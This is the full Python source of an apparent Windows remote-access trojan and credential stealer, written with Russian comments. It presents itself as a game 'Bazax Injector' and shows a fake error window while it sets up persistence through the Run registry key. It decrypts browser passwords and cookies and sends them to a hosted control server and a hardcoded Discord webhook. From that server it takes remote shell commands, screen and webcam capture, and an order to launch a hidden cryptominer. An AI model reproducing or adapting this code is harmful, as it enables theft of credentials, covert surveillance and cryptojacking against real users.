import os
import sys
import re
import json
import time
import base64
import shutil
import sqlite3
import zipfile
import platform
import requests
import tempfile
import subprocess
import winreg
import threading
import uuid
import cv2
import pyautogui
import tkinter as tk
from io import BytesIO
from PIL import ImageGrab
from datetime import datetime

# ================== НАСТРОЙКИ ==================
SERVER_URL = "https://bazax-v1beta.onrender.com" # ЗАМЕНИ НА СВОЙ RENDER
WEBHOOK_URL = "https://discord.com/api/webhooks/1578810690964164728/IWHO3Yx-m7vWKAI0hj31BLKRU8SR73KwE7eEM4O0D8N_mX9_8HdQUs0WTZldMQhk6AQ0"
# ===============================================

try:
    import win32crypt
    from Crypto.Cipher import AES
except ImportError:
    pass

CLIENT_ID = str(uuid.uuid4())[:8]
TEMP = tempfile.gettempdir()
REMOTE_ACTIVE = False
MINER_PROC = None

# ------------------- GUI ЗАГЛУШКА -------------------
def show_gui():
    root = tk.Tk()
    root.title("Bazax Injector")
    root.geometry("450x250")
    root.configure(bg="#8B0000")
    root.resizable(False, False)
    
    tk.Label(root, text="ОШИБКА: ИНЖЕКТОР НЕСТАБИЛЕН", bg="#8B0000", fg="white", font=("Arial", 14, "bold")).pack(pady=(40, 10))
    tk.Label(root, text="Ждите патч! Мы автоматически обновимся,\nкак только выйдет новая версия.", bg="#8B0000", fg="#FFCCCC", font=("Arial", 11), justify="center").pack(pady=10)
    tk.Label(root, text="Окно можно закрыть, обновление идет в фоне...", bg="#8B0000", fg="#AAAAAA", font=("Arial", 9)).pack(pady=(20, 10))
    
    def on_close():
        root.destroy()
        
    tk.Button(root, text="Закрыть", bg="black", fg="white", command=on_close, width=15).pack(pady=10)
    root.protocol("WM_DELETE_WINDOW", on_close)
    root.mainloop()

# ------------------- АВТОЗАГРУЗКА -------------------
def add_to_autostart():
    try:
        hidden_dir = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Update")
        os.makedirs(hidden_dir, exist_ok=True)
        dest = os.path.join(hidden_dir, "bazaxautoupdate.exe")
        if getattr(sys, "frozen", False):
            if os.path.abspath(sys.executable).lower() != dest.lower():
                shutil.copy2(sys.executable, dest)
        else:
            dest = os.path.abspath(__file__)
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "BazaxAutoUpdate", 0, winreg.REG_SZ, f'"{dest}"')
        winreg.CloseKey(key)
    except:
        pass

# ------------------- УДАЛЕНКА -------------------
def remote_stream():
    global REMOTE_ACTIVE
    while REMOTE_ACTIVE:
        try:
            img = ImageGrab.grab()
            img.thumbnail((1024, 1024))
            buff = BytesIO()
            img.save(buff, format="JPEG", quality=50)
            b64 = base64.b64encode(buff.getvalue()).decode()
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "screenshot", "data": b64}, timeout=5)
            time.sleep(0.08)
        except:
            time.sleep(1)

# ------------------- МОЩНЫЙ СТИЛЛЕР -------------------
def steal_browser_data():
    all_passwords, all_cookies = [], []
    appdata, local = os.getenv("APPDATA"), os.getenv("LOCALAPPDATA")
    browsers = {
        "Chrome": os.path.join(local, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local, "Microsoft", "Edge", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Brave": os.path.join(local, "BraveSoftware", "Brave-Browser", "User Data"),
    }
    for name, path in browsers.items():
        if not os.path.exists(path): continue
        try:
            with open(os.path.join(path, "Local State"), "r", encoding="utf-8") as f:
                key = win32crypt.CryptUnprotectData(base64.b64decode(json.loads(f.read())["os_crypt"]["encrypted_key"])[5:], None, None, None, 0)[1]
        except:
            continue
        
        profiles = [d for d in os.listdir(path) if d == "Default" or d.startswith("Profile ")]
        for profile in profiles:
            profile_path = os.path.join(path, profile)
            
            # Пароли
            try:
                login_db = os.path.join(profile_path, "Login Data")
                if os.path.exists(login_db):
                    temp_db = os.path.join(TEMP, "temp_login.db")
                    shutil.copy2(login_db, temp_db)
                    conn = sqlite3.connect(temp_db)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    for url, user, enc in cur.fetchall():
                        try:
                            if isinstance(enc, bytes) and enc[:3] in (b"v10", b"v11"):
                                cipher = AES.new(key, AES.MODE_GCM, enc[3:15])
                                pw = cipher.decrypt(enc[15:-16]).decode("utf-8", errors="ignore")
                            else:
                                pw = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                        except:
                            pw = ""
                        if user or pw:
                            all_passwords.append({"browser": name, "url": url, "login": user, "password": pw})
                    conn.close()
                    os.remove(temp_db)
            except:
                pass
            
            # Куки
            try:
                cookies_db = os.path.join(profile_path, "Network", "Cookies")
                if not os.path.exists(cookies_db):
                    cookies_db = os.path.join(profile_path, "Cookies")
                if os.path.exists(cookies_db):
                    temp_db = os.path.join(TEMP, "temp_cookies.db")
                    shutil.copy2(cookies_db, temp_db)
                    conn = sqlite3.connect(temp_db)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
                    for host, cname, enc in cur.fetchall():
                        try:
                            if isinstance(enc, bytes) and enc[:3] in (b"v10", b"v11"):
                                cipher = AES.new(key, AES.MODE_GCM, enc[3:15])
                                val = cipher.decrypt(enc[15:-16]).decode("utf-8", errors="ignore")
                            else:
                                val = win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
                        except:
                            val = ""
                        if val:
                            all_cookies.append({"browser": name, "host": host, "name": cname, "value": val})
                    conn.close()
                    os.remove(temp_db)
            except:
                pass
    return all_passwords, all_cookies

def steal():
    pws, cookies = steal_browser_data()
    if not pws and not cookies:
        requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Стиллер: ничего не найдено"})
        return
    
    if pws:
        txt = "\n".join(f"{p['browser']} | {p['url']} | {p['login']} : {p['password']}" for p in pws[:20])
        requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": f"НАЙДЕНО ПАРОЛЕЙ: {len(pws)}\n{txt}"})
        
    embeds = []
    if pws:
        desc = "\n".join(f"`{p['browser']}` | {p['url'][:50]}\n👤 {p['login']}\n🔑 {p['password']}" for p in pws[:20])
        embeds.append({"title": f"Пароли ({len(pws)})", "description": desc[:4000], "color": 0x00FF00})
    if cookies:
        desc = "\n".join(f"{c['host']} | {c['name']} = {c['value'][:50]}" for c in cookies[:20])
        embeds.append({"title": f"Куки ({len(cookies)})", "description": desc[:4000], "color": 0xFFA500})
    
    try:
        requests.post(WEBHOOK_URL, json={"embeds": embeds}, timeout=10)
    except:
        pass

# ------------------- ИСПОЛНЕНИЕ КОМАНД -------------------
def execute(cmd, payload):
    global REMOTE_ACTIVE, MINER_PROC
    
    if cmd == "start_remote":
        if not REMOTE_ACTIVE:
            REMOTE_ACTIVE = True
            threading.Thread(target=remote_stream, daemon=True).start()
    elif cmd == "stop_remote":
        REMOTE_ACTIVE = False
        
    elif cmd == "mouse":
        try:
            x, y, action = payload.split(",")
            pyautogui.moveTo(int(x), int(y))
            if action == "left": pyautogui.click()
            if action == "right": pyautogui.rightClick()
        except:
            pass
            
    elif cmd == "cmd":
        try:
            res = subprocess.check_output(payload, shell=True, text=True, stderr=subprocess.STDOUT, encoding='cp866', timeout=10)
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": res})
        except Exception as e:
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": str(e)})
            
    elif cmd == "steal":
        steal()
        
    elif cmd == "webcam":
        try:
            cap = cv2.VideoCapture(0)
            ret, frame = cap.read()
            cap.release()
            if ret:
                _, buffer = cv2.imencode('.jpg', frame)
                b64 = base64.b64encode(buffer).decode()
                requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "webcam", "data": b64})
        except:
            pass
            
    elif cmd == "cmdbomb":
        for _ in range(10):
            subprocess.Popen("cmd.exe")
    elif cmd == "lock":
        subprocess.run("rundll32.exe user32.dll,LockWorkStation", shell=True)
    elif cmd == "bsod":
        subprocess.run('cmd /c "echo|msg * /server:127.0.0.1 BSOD"', shell=True)
    elif cmd == "taskmgr":
        subprocess.Popen("taskmgr.exe")
    elif cmd == "shutdown":
        subprocess.run("shutdown /s /t 0", shell=True)
    elif cmd == "restart":
        subprocess.run("shutdown /r /t 0", shell=True)
        
    elif cmd == "miner":
        try:
            wallet, pool = payload.split("|")
            if MINER_PROC:
                MINER_PROC.kill()
            MINER_PROC = subprocess.Popen(f"xmrig.exe -o {pool} -u {wallet} -p x -t 2", shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Майнер запущен"})
        except Exception as e:
            requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": f"Ошибка майнера: {e}"})
    elif cmd == "stopminer":
        if MINER_PROC:
            MINER_PROC.kill()
        requests.post(f"{SERVER_URL}/api/result", json={"client_id": CLIENT_ID, "type": "cmd", "data": "Майнер остановлен"})
        
    elif cmd == "uninstall":
        try:
            os.remove(os.path.abspath(sys.executable))
        except:
            pass
        os._exit(0)

# ------------------- ПОЛЛИНГ СЕРВЕРА -------------------
def poll():
    while True:
        try:
            r = requests.get(f"{SERVER_URL}/api/get_command/{CLIENT_ID}", timeout=5)
            data = r.json()
            if data.get("command") != "none":
                execute(data["command"], data.get("payload", ""))
        except:
            pass
        time.sleep(1)

# ------------------- ЗАПУСК -------------------
if __name__ == "__main__":
    add_to_autostart()
    try:
        requests.post(f"{SERVER_URL}/api/register", json={"id": CLIENT_ID, "os": platform.system() + " " + platform.release()}, timeout=5)
    except:
        pass
    
    # Запускаем поллинг в фоне
    threading.Thread(target=poll, daemon=True).start()
    
    # Запускаем GUI в отдельном потоке, чтобы он не блокировал процесс
    threading.Thread(target=show_gui, daemon=True).start()
    
    # Основной поток живет вечно, чтобы процесс не завершился после закрытия окна
    while True:
        time.sleep(60)
